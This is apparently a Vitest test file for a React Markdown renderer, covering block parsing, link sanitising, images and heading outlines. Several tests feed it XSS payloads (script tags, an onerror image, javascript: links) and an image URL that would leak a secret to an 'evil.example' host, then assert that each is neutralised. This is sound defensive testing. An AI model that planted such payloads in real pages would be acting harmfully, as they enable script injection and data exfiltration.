import { renderToStaticMarkup } from "react-dom/server"
import { createElement, Fragment } from "react"
import { describe, expect, it } from "vitest"
import { Markdown, markdownOutline, markdownToText, parseBlocks, renderMarkdown, safeHref } from "./markdown"

const html = (source: string) => renderToStaticMarkup(createElement(Fragment, null, renderMarkdown(source)))

describe("parseBlocks", () => {
  it("groups headings, paragraphs, lists, quotes and code", () => {
    const blocks = parseBlocks("# Title\n\nOne\nline\n\n- a\n- b\n\n1. x\n\n> quote\n\n```\ncode\n```")
    expect(blocks.map((b) => b.kind)).toEqual(["heading", "paragraph", "list", "list", "quote", "code"])
    expect(blocks[1]).toEqual({ kind: "paragraph", text: "One\nline" })
    expect(blocks[2]).toEqual({ kind: "list", ordered: false, items: ["a", "b"] })
  })

  it("reads ---, *** and ___ on a line of their own as a rule (the notes editor's divider)", () => {
    expect(parseBlocks("Above\n\n---\n\nBelow\n***\n___").map((b) => b.kind)).toEqual(["paragraph", "rule", "paragraph", "rule", "rule"])
    expect(html("a\n\n---\n\nb")).toContain("<hr")
    // Not a rule: a bullet list, bold, or dashes inside a sentence.
    expect(parseBlocks("- - x\n**bold**\nwait --- what").map((b) => b.kind)).toEqual(["list", "paragraph"])
    expect(markdownToText("One\n\n---\n\nTwo")).toBe("One Two")
  })
})

describe("renderMarkdown", () => {
  it("renders inline emphasis, code and links", () => {
    const out = html("**bold** *it* `x` [site](https://example.com)")
    expect(out).toContain("<strong>bold</strong>")
    expect(out).toContain("<em>it</em>")
    expect(out).toContain(">x</code>")
    expect(out).toContain('href="https://example.com/"')
  })

  it("never produces raw HTML from the source", () => {
    const out = html('<script>alert(1)</script> <img src=x onerror="y">')
    expect(out).not.toContain("<script>")
    expect(out).not.toContain("<img")
    expect(out).toContain("&lt;script&gt;")
  })

  it("drops unsafe link protocols", () => {
    const out = html("[click](javascript:alert(1))")
    expect(out).not.toContain("href")
  })

  it("joins a paragraph's lines by default, as standard Markdown does", () => {
    expect(html("One\nline")).toBe("<p class=\"my-3 leading-7 first:mt-0 last:mb-0\">One line</p>")
  })

  it("keeps single line breaks with breaks (notes, ideas, chat)", () => {
    const out = renderToStaticMarkup(createElement(Fragment, null, renderMarkdown("Milk\nBread **fresh**\nEggs\n\n> one\n> two", { breaks: true })))
    expect(out).toContain("Milk<br/>Bread <strong>fresh</strong><br/>Eggs")
    expect(out).toContain("one<br/>two")
    expect(renderToStaticMarkup(createElement(Markdown, { source: "a\nb", breaks: true }))).toContain("a<br/>b")
  })

  it("starts headings at h2 because the page owns the h1", () => {
    expect(html("# Top")).toMatch(/^<h2/)
  })
})

describe("safeHref", () => {
  it("allows web, mail and same-site links only", () => {
    expect(safeHref("https://a.cz")).toBe("https://a.cz/")
    expect(safeHref("mailto:a@b.cz")).toBe("mailto:a@b.cz")
    expect(safeHref("/cv")).toBe("/cv")
    expect(safeHref("//evil.com")).toBeNull()
    expect(safeHref("data:text/html,x")).toBeNull()
  })
})

describe("markdownToText", () => {
  it("strips syntax for previews", () => {
    expect(markdownToText("## Hi\n- **bold** [link](https://x.y)")).toBe("Hi bold link")
  })

  it("keeps an image's alt text only", () => {
    expect(markdownToText("![The login screen](https://x.y/a.png) after")).toBe("The login screen after")
  })
})

describe("images", () => {
  it("turns a line of images into a figure, and consecutive lines into one gallery", () => {
    const blocks = parseBlocks("![One](https://x.y/1.png)\n![Two](https://x.y/2.png) ![Three](/3.png)\n\n![Solo](https://x.y/4.png)")
    expect(blocks).toEqual([
      {
        kind: "images",
        items: [
          { alt: "One", src: "https://x.y/1.png" },
          { alt: "Two", src: "https://x.y/2.png" },
          { alt: "Three", src: "/3.png" },
        ],
      },
      { kind: "images", items: [{ alt: "Solo", src: "https://x.y/4.png" }] },
    ])
  })

  it("renders lazy images with captions, a gallery grid for several, and drops unsafe sources", () => {
    const single = html("![Landing page](https://x.y/1.png)")
    expect(single).toContain('<img src="https://x.y/1.png" alt="Landing page" loading="lazy"')
    expect(single).toContain("<figcaption")
    expect(single).not.toContain("data-gallery")
    expect(html("![a](https://x.y/1.png)\n![b](https://x.y/2.png)")).toContain('data-gallery="true"')
    expect(html("![x](javascript:alert(1))")).not.toContain("<img")
  })

  it("links an image that sits inside a sentence", () => {
    expect(html("See ![the chart](https://x.y/c.png) here")).toContain('<a href="https://x.y/c.png"')
  })

  it("with images={false} loads nothing: image lines become links", () => {
    const out = renderToStaticMarkup(
      createElement(Markdown, { source: "![leak](https://evil.example/?d=secret)\n![b](javascript:x)", images: false }),
    )
    expect(out).not.toContain("<img")
    expect(out).toContain('<a href="https://evil.example/?d=secret"')
    expect(out).not.toContain("javascript:")
  })
})

describe("outline", () => {
  const body = "Intro\n\n## The problem\n\nText\n\n### Plan **A**\n\n## The problem\n\n## Plánuj směny"

  it("lifts the top heading level to h2 and gives every heading a unique id", () => {
    expect(markdownOutline(body)).toEqual([
      { id: "the-problem", text: "The problem", level: 2 },
      { id: "plan-a", text: "Plan A", level: 3 },
      { id: "the-problem-2", text: "The problem", level: 2 },
      { id: "planuj-smeny", text: "Plánuj směny", level: 2 },
    ])
    const out = renderToStaticMarkup(createElement(Markdown, { source: body, outline: true }))
    expect(out).toContain('<h2 id="the-problem"')
    expect(out).toContain('<h3 id="plan-a"')
  })

  it("leaves the default rendering alone", () => {
    expect(html("## Title")).toMatch(/^<h3 class=/)
  })
})
